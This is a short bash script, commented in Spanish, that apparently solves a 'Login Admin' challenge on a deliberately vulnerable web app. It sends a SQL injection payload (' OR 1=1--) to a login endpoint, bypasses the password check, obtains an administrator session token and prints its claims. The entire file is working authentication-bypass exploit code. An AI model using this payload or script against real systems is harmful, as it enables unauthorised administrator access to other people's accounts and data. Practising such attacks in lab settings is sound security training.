#!/usr/bin/env bash
# SQLi en el login: acceso como administrador sin contraseña
source "$(dirname "$0")/lib.sh"
probar(){ req -o /dev/null -w '%{http_code}' "$BASE/rest/user/login" -H "$J" -d "$(jq -n --arg e "$1" '{email:$e,password:"x"}')"; }
echo "CONTROL ' OR 1=2-- -> $(probar "' OR 1=2--")"
echo "ATAQUE  ' OR 1=1-- -> $(probar "' OR 1=1--")"
T=$(login "' OR 1=1--" x | token)
echo "SESION  $(claims "$T")"
reto "Login Admin"
